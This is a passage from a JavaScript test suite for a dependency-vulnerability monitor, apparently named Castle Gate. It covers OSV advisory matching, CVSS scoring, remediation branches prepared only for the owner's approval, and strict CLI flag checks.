    fs.writeFileSync(cdx, JSON.stringify({ bomFormat: 'CycloneDX', specVersion: '1.5', components: [{ type: 'library', name: 'transitive-lib', version: '2.0.0', purl: 'pkg:npm/transitive-lib@2.0.0' }, { type: 'library', name: 'x', version: '1.0.0', purl: 'pkg:npm/%40scope/x@1.0.0' }] }));
    const rec = JSON.parse(fs.readFileSync(path.join(dir, 'npm', 'GHSA-aaaa-bbbb-cccc.json'), 'utf8'));
    const seen = [];
    const port = await listen(http.createServer((req, res) => {
      let body = ''; req.on('data', c => { body += c; });
      req.on('end', () => {
        seen.push(`${req.method} ${req.url}`);
        res.setHeader('content-type', 'application/json');
        if (req.url === '/v1/querybatch') { const q = JSON.parse(body).queries; return res.end(JSON.stringify({ results: q.map(x => (x.package.name === 'transitive-lib' ? { vulns: [{ id: rec.id, modified: rec.modified }] } : {})) })); }
        if (req.url === `/v1/vulns/${rec.id}`) return res.end(JSON.stringify(rec));
        res.statusCode = 404; res.end('{}');
      });
    }));
    const r = await monitor.runVulnWatch({ sbomPath: cdx, intelSource: 'osv-api', osvApiUrl: `http://127.0.0.1:${port}` });
    assert.deepStrictEqual(r.observation.matches.map(m => m.key), ['transitive-lib@2.0.0#CVE-2026-1000']);
    assert.match(r.observation.sbom.format, /CycloneDX/);
    assert.deepStrictEqual(seen, ['POST /v1/querybatch', `GET /v1/vulns/${rec.id}`]);
  });

  it('OSV range semantics: introduced/fixed/last_affected/limit and explicit versions', () => {
    const intel = monitor.intel;
    const a = (events) => ({ package: { ecosystem: 'npm', name: 'p' }, ranges: [{ type: 'SEMVER', events }] });
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '0' }, { fixed: '1.2.4' }]), '1.2.3').affected, true);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '0' }, { fixed: '1.2.4' }]), '1.2.4').affected, false);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '0' }, { fixed: '1.2.4' }]), '1.2.4-beta.1').affected, true);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '1.0.0' }, { last_affected: '1.5.0' }]), '1.5.0').affected, true);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '1.0.0' }, { last_affected: '1.5.0' }]), '1.5.1').affected, false);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '1.0.0' }, { fixed: '1.1.0' }, { introduced: '2.0.0' }]), '2.3.0').affected, true);
    assert.strictEqual(intel.affectedEntryMatches(a([{ introduced: '1.0.0' }, { fixed: '1.1.0' }, { introduced: '2.0.0' }]), '1.5.0').affected, false);
    assert.strictEqual(intel.affectedEntryMatches({ ...a([]), versions: ['0.9.9'] }, '0.9.9').affected, true);
    const { scoreVector } = require('../castle-gate/monitor/cvss');
    assert.strictEqual(scoreVector('CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H').score, 10);
    assert.strictEqual(scoreVector('CVSS:3.0/AV:L/AC:H/PR:H/UI:R/S:U/C:L/I:N/A:N').score, 1.8);
    assert.strictEqual(scoreVector('CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N').score, null);
  });
});

describe('monitor remediate: local branch for owner approval (never push/merge/deploy)', { skip: NO_GIT }, () => {
  function gitRepo() {
    const repo = tmp('repo-');
    const g = (...a) => execFileSync('git', a, { cwd: repo, stdio: ['ignore', 'pipe', 'pipe'], encoding: 'utf8' }).trim();
    g('init', '--quiet', '-b', 'main');
    g('config', 'user.name', 'Owner'); g('config', 'user.email', 'owner@example.invalid');
    fs.writeFileSync(path.join(repo, 'package.json'), JSON.stringify({ name: 'castle-demo-site', version: '1.0.0', private: true, dependencies: { 'castle-demo-lib': '^1.2.0' } }, null, 2) + '\n');
    fs.writeFileSync(path.join(repo, 'package-lock.json'), JSON.stringify(lockfile({ 'castle-demo-lib': '1.2.3', 'transitive-lib': '2.0.0' }), null, 2) + '\n');
    fs.writeFileSync(path.join(repo, 'index.html'), '<!doctype html><html lang="es"><head><title>x</title></head><body><main>hola</main></body></html>\n');
    // A hook that would prove repository hooks run (they must not).
    fs.writeFileSync(path.join(repo, '.git', 'hooks', 'pre-commit'), '#!/bin/sh\ntouch "$GIT_DIR/../HOOK_RAN"\nexit 1\n', { mode: 0o755 });
    g('add', '.'); g('-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'init');
    return { repo, g };
  }

  it('plan mode: creates castle-gate/fix-<pkg>-<version> locally with only the manifest change, no push, checkout untouched', async () => {
    const { repo, g } = gitRepo();
    const { dir, w } = intelDir();
    w(osvRecord('GHSA-kev1-kev2-kev3', 'castle-demo-lib', [{ introduced: '1.0.0' }, { fixed: '1.2.4' }, { introduced: '2.0.0' }, { fixed: '2.0.5' }], { aliases: ['CVE-2026-2000'] }));
    // 1.2.4 is itself hit by a later advisory: the minimal SAFE version is 1.2.6
    w(osvRecord('GHSA-regr-regr-regr', 'castle-demo-lib', [{ introduced: '1.2.4' }, { fixed: '1.2.6' }]));
    const out = tmp('remediation-out-');
    const headBefore = g('rev-parse', 'HEAD');
    const res = await monitor.remediate.prepareRemediation({ repo, advisory: 'CVE-2026-2000', intelSource: dir, level: 'C1', out });
    const plan = res.plan;
    assert.strictEqual(plan.status, 'branch-prepared');
    assert.strictEqual(plan.mode, 'plan');
    assert.strictEqual(plan.target_version, '1.2.6');
    assert.ok(plan.rejected_still_vulnerable.includes('1.2.4'));
    assert.strictEqual(plan.branch, 'castle-gate/fix-castle-demo-lib-1.2.6');
    assert.deepStrictEqual(plan.files_changed, ['package.json']);
    assert.strictEqual(plan.change.to_spec, '^1.2.6');
    assert.strictEqual(plan.push, 'never'); assert.strictEqual(plan.merge, 'never'); assert.strictEqual(plan.deploy, 'never');
    assert.strictEqual(plan.lockfile_regenerated, false);
    assert.strictEqual(plan.advisory_resolved_in_lockfile, false, 'honest: lockfile not yet regenerated in plan mode');
    assert.ok(plan.commands.some(c => c.startsWith('npm install castle-demo-lib@1.2.6 --package-lock-only --ignore-scripts')));
    assert.ok(plan.commands.some(c => /OWNER-APPROVED STEP/.test(c) && /gh pr create --draft/.test(c)));
    assert.strictEqual(res.exitCode, 2);
    assert.ok(plan.owner_checkout_untouched);
    assert.ok(Number.isInteger(plan.gate_scan.exit_code), 'Castle Gate scan ran on the prepared tree');
    // git state
    assert.strictEqual(g('rev-parse', 'HEAD'), headBefore);
    assert.strictEqual(g('symbolic-ref', '--short', 'HEAD'), 'main');
    assert.strictEqual(g('status', '--porcelain'), '');
    assert.deepStrictEqual(g('diff', '--name-only', `main..${plan.branch}`).split('\n'), ['package.json']);
    assert.strictEqual(JSON.parse(g('show', `${plan.branch}:package.json`)).dependencies['castle-demo-lib'], '^1.2.6');
    assert.strictEqual(g('rev-list', '--count', `main..${plan.branch}`), '1');
    assert.strictEqual(g('remote'), '', 'no remote was added');
    assert.strictEqual(g('config', `branch.${plan.branch}.pushRemote`), 'castle-gate-no-push');
    assert.strictEqual(g('worktree', 'list').split('\n').length, 1, 'temporary worktree removed');
    assert.ok(!fs.existsSync(path.join(repo, 'HOOK_RAN')), 'repository hooks are never executed');
    const md = fs.readFileSync(path.join(out, 'PR-DESCRIPTION.md'), 'utf8');
    assert.match(md, /did \*\*not\*\* push, open a PR, merge or deploy/);
    assert.match(md, /https:\/\/github\.com\/advisories\/GHSA-kev1-kev2-kev3/);
    assert.match(md, /Owner approval required/);
    // never overwrites an existing branch
    await assert.rejects(monitor.remediate.prepareRemediation({ repo, advisory: 'CVE-2026-2000', intelSource: dir, level: 'C1', out: tmp('o2-') }), /already exists/);
  });

  it('transitive dependency => npm overrides; not-affected advisory => no branch; CLI strictness', async () => {
    const { repo, g } = gitRepo();
    const { dir } = intelDir();
    const res = await monitor.remediate.prepareRemediation({ repo, advisory: 'GHSA-aaaa-bbbb-cccc', intelSource: dir, level: 'C1', out: tmp('o-') });
    assert.strictEqual(res.plan.change.kind, 'override');
    assert.strictEqual(JSON.parse(g('show', `${res.plan.branch}:package.json`)).overrides['transitive-lib'], '^2.0.1');
    assert.ok(res.plan.commands.some(c => c.startsWith('npm install --package-lock-only --ignore-scripts')));
    const na = await monitor.remediate.prepareRemediation({ repo, advisory: 'GHSA-not-affected', intelSource: dir, level: 'C1', out: tmp('o-') });
    assert.strictEqual(na.plan.status, 'not-affected');
    assert.strictEqual(na.exitCode, 0);
    assert.strictEqual(await runCli(['monitor', 'remediate', '--repo', repo, '--advisory', 'X', '--intel', dir]), 3, '--level is required');
    assert.strictEqual(await runCli(['monitor', 'remediate', '--repo', repo, '--advisory', 'X', '--intel', dir, '--level', 'C1', '--push']), 3, 'there is no push flag');
  });
});

describe('monitor CLI end to end', { skip: NO_OPENSSL }, () => {
  it('baseline -> run -> verify with strict flags; never overwrites a baseline', async () => {
    const site = await startSite();
    const dir = tmp('cli-');
    const bfile = path.join(dir, 'baseline.json');
    const common = ['--ca', PKI.caPath, '--http-port', String(site.redirector), '--skip', 'dns'];
    assert.strictEqual(await runCli(['monitor', 'baseline', '--site-url', site.url, '--key', KEYFILE, '--out', bfile, ...common]), 0);
    assert.strictEqual(await runCli(['monitor', 'baseline', '--site-url', site.url, '--key', KEYFILE, '--out', bfile, ...common]), 3);
    const state = path.join(dir, 'state');
    const alertsOut = path.join(dir, 'alerts.json');
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', KEYFILE, '--alerts-out', alertsOut, ...common]), 0);
    assert.deepStrictEqual(JSON.parse(fs.readFileSync(alertsOut, 'utf8')).alerts, []);
    site.state.headers = { 'content-security-policy': null };
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', KEYFILE, '--alerts-out', alertsOut, ...common]), 1);
    const al = JSON.parse(fs.readFileSync(alertsOut, 'utf8')).alerts;
    assert.ok(al.some(a => a.type === 'header-weakened' && /Content-Security-Policy removed/.test(a.title)));
    assert.strictEqual(await runCli(['monitor', 'verify', '--state-dir', state, '--pubkey', PUBFILE]), 0);
    assert.strictEqual(await runCli(['monitor', 'verify', '--state-dir', state, '--pubkey', KEYFILE.replace('private', 'nope')]), 3);
    // strictness
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', KEYFILE, '--deploy']), 3);
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', KEYFILE, '--skip', 'tls']), 3);
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', KEYFILE, '--notify-webhook', 'http://hooks.example.com/x']), 3);
    assert.strictEqual(await runCli(['monitor', 'verify', '--state-dir', state]), 3);
    assert.strictEqual(await runCli(['monitor', 'frobnicate']), 3);
    assert.strictEqual(await runCli(['monitor', 'help']), 0);
    // public key cannot sign
    assert.strictEqual(await runCli(['monitor', 'run', '--site-url', site.url, '--baseline', bfile, '--state-dir', state, '--key', PUBFILE, ...common]), 3);
  });

  it('example workflow is disabled by default (no schedule trigger, not under .github/workflows)', () => {
    const wf = fs.readFileSync(path.join(__dirname, '..', 'docs', 'examples', 'castle-gate-monitor.yml'), 'utf8');
    assert.ok(!/^\s*schedule\s*:/m.test(wf), 'schedule must stay commented out');
    assert.match(wf, /workflow_dispatch/);
    assert.ok(!/git push|gh pr create(?! --draft)|deploy/i.test(wf.replace(/^\s*#.*$/gm, '')), 'workflow never pushes/deploys');
  });
});
